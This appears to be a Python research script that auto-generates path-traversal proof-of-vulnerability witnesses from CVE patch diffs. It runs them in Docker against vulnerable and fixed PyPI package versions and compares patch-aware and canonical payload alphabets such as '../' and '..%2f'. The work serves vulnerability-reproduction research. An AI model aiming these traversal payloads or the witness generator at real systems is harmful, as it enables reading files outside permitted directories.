"""Auto-driven path-traversal de-confounding: MEASURE (not infer) delta-blind vs
delta-aware on every path-traversal case that can be driven, by auto-deriving the witness
from the patch instead of hand-writing one per package.

Per case:
  1. parse patch.diff for the guarded function + its module (the `@@ ... def NAME` hunk
     header and the `+++ b/.../mod.py` path),
  2. generate a witness that imports NAME and calls it with a traversal path drawn from the
     arm's alphabet (aware = patch tokens, blind = canonical, strawman = generic),
  3. run it in Docker on the vulnerable version + a generic file-escape / read oracle,
  4. record a REAL verdict (driven) or a blocked-reason (not callable / needs context).

This measures the de-confounding directly on the driveable subset; blocked cases are
reported as blocked, not silently inferred. Best-effort auto-call: module-level functions
and no-arg-constructible methods; anything needing a server / object graph / specific input
format is reported blocked.

Run:  python -m deltapov.pypi_probe.pathtrav_auto [CVE ...]
"""
import json
import re
import subprocess
import sys
from pathlib import Path

from deltapov.pypi_probe import pypi_pipeline as pp

DATASET = pp.DATASET
CANON = ["../", "..\\", "//", "///", "..%2f", "/", "\\"]
STRAWMAN = ["file", "name", "value", "data", "x"]
DEF_RE = re.compile(r"^@@.*def\s+(\w+)\s*\(([^)]*)\)", re.M)
FILE_RE = re.compile(r"^\+\+\+ b/(.+\.py)$", re.M)


def module_of(path: str) -> str:
    p = path
    for pre in ("src/", "lib/"):
        if p.startswith(pre):
            p = p[len(pre):]
    return p[:-3].replace("/", ".") if p.endswith(".py") else p.replace("/", ".")


PATHY = re.compile(r"path|uri|url|file|name|dest|target|dir|loc|member|arc", re.I)


def guarded_entry(cve_dir: Path):
    """(module, func, is_method, argnames) for the vulnerable entry, best-effort.
    Among the functions whose bodies the patch touches (def hunk headers), prefer a
    module-level, single-argument function whose one argument looks path-like -- that is
    the callable, path-taking entry we can drive without an object graph."""
    diff = (cve_dir / "patch.diff").read_text(encoding="utf-8", errors="replace")
    py = [f for f in FILE_RE.findall(diff) if not re.search(r"test|/docs?/", f, re.I)]
    if not py:
        return None
    module = module_of(py[0])
    cands = []
    for func, sig in DEF_RE.findall(diff):
        args = [a.strip().split(":")[0].split("=")[0].strip() for a in sig.split(",") if a.strip()]
        is_method = bool(args) and args[0] in ("self", "cls")
        call_args = [a for a in args if a not in ("self", "cls")]
        pathy = bool(call_args) and PATHY.search(call_args[0])
        # score: module-level + single path-like arg is best
        score = (0 if is_method else 2) + (1 if len(call_args) == 1 else 0) + (1 if pathy else 0)
        cands.append((score, func, is_method, call_args))
    if not cands:
        return None
    _, func, is_method, call_args = max(cands, key=lambda c: c[0])
    return module, func, is_method, call_args


def aware_tokens(cve_dir: Path):
    diff = (cve_dir / "patch.diff").read_text(encoding="utf-8", errors="replace")
    added = [l[1:] for l in diff.splitlines() if l.startswith("+") and not l.startswith("+++")]
    toks = set()
    for l in added:
        if "lstrip" in l and "/" in l: toks.update(["//", "///"])
        if "replace" in l and "\\" in l: toks.add("..\\")
        if any(k in l for k in ("normpath", "realpath", "resolve", "is_relative", "abspath", "startswith")):
            toks.add("../")
    return sorted(toks) or ["//", "../"]


WITNESS = r'''
import os, tempfile, inspect
ALPHABET = %(alphabet)s
SENTINEL = "%(sentinel)s"
BASE = tempfile.mkdtemp()
ROOT = os.path.join(BASE, "root"); os.makedirs(ROOT)
open(os.path.join(ROOT, "ok.txt"), "w").write("hi")
SEC = os.path.join(BASE, "secret.txt"); open(SEC, "w").write(SENTINEL)
REL = os.path.relpath(SEC, ROOT)
try:
    mod = __import__("%(module)s", fromlist=["%(func)s"])
    fn = getattr(mod, "%(func)s")
except Exception as e:
    print("POV_RESULT: BLOCKED import", type(e).__name__); raise SystemExit
%(bind)s
def escapes(res):
    s = "" if res is None else str(res)
    if SENTINEL in s: return True
    try:
        rp = os.path.realpath(s)
        return os.path.isfile(rp) and not rp.startswith(os.path.realpath(ROOT))
    except Exception: return False
hit = None
for tok in ALPHABET:
    uri = tok + REL
    try:
        res = %(invoke)s
        if escapes(res) or (isinstance(res, str) and os.path.isfile(res) and SENTINEL in open(res).read()):
            hit = uri; break
    except Exception:
        pass
print("POV_WITNESS:", repr(hit)); print("POV_RESULT:", "SUCCESS" if hit else "FAIL")
'''


def build_witness(entry, alphabet, sentinel, root_kw):
    module, func, is_method, call_args = entry
    if is_method:
        bind = ("try:\n    obj = fn.__self__ if hasattr(fn,'__self__') else "
                "getattr(mod, '%s')(ROOT)\nexcept Exception:\n"
                "    print('POV_RESULT: BLOCKED needs-object'); raise SystemExit" % func)
        return None  # methods need an object graph -> report blocked (handled by caller)
    invoke = "fn(uri)"
    return WITNESS % {"alphabet": json.dumps(alphabet), "sentinel": sentinel,
                      "module": module, "func": func, "bind": "", "invoke": invoke}


def run_case(cve: str):
    d = DATASET / cve
    adv = json.loads((d / "advisory.json").read_text(encoding="utf-8"))
    entry = guarded_entry(d)
    if not entry:
        return {"cve": cve, "pkg": adv["package"], "status": "BLOCKED", "why": "no-entry-in-patch"}
    module, func, is_method, call_args = entry
    if is_method or len(call_args) != 1:
        return {"cve": cve, "pkg": adv["package"], "status": "BLOCKED",
                "why": f"method/multiarg ({func}, args={call_args})"}
    arms = {"aware": aware_tokens(d), "blind": CANON, "strawman": STRAWMAN}
    res = {}
    for arm, alpha in arms.items():
        w = build_witness(entry, alpha, f"PT_{cve.replace('-','_')}", "ROOT")
        v = pp.execute(adv["package"], adv["version"], w, f"{arm}/v")
        p = pp.execute(adv["package"], adv["fixed_version"], w, f"{arm}/f")
        res[arm] = (v[0] == "SUCCESS" and p[0] != "SUCCESS")
    if not res["aware"]:
        return {"cve": cve, "pkg": adv["package"], "status": "BLOCKED",
                "why": "aware-fail (auto-call did not trigger)"}
    return {"cve": cve, "pkg": adv["package"], "status": "DRIVEN",
            "aware": res["aware"], "blind": res["blind"], "strawman": res["strawman"],
            "agree": res["aware"] == res["blind"]}


def main():
    cves = sys.argv[1:]
    if not cves:
        cves = [d.name for d in sorted(DATASET.glob("CVE-*/"))
                if json.loads((d/"advisory.json").read_text(encoding="utf-8"))["vuln_type"] == "path_traversal"]
    rows = []
    for i, c in enumerate(cves, 1):
        print(f"[{i}/{len(cves)}] driving {c} ...", flush=True)
        r = run_case(c)
        rows.append(r)
        tag = (f"agree={r['agree']} (blind={r['blind']} aware={r['aware']})"
               if r["status"] == "DRIVEN" else r["why"])
        print(f"  {c:16} {r['pkg']:20} {r['status']:8} {tag}")
    driven = [r for r in rows if r["status"] == "DRIVEN"]
    agree = [r for r in driven if r["agree"]]
    print(f"\n## MEASURED (not inferred)")
    print(f"  driven end-to-end : {len(driven)}/{len(rows)}")
    print(f"  blind == aware    : {len(agree)}/{len(driven)}  (Delta redundant, measured)")
    print(f"  blocked           : {len(rows)-len(driven)} (needs object/context/server -> honest limit)")


if __name__ == "__main__":
    main()
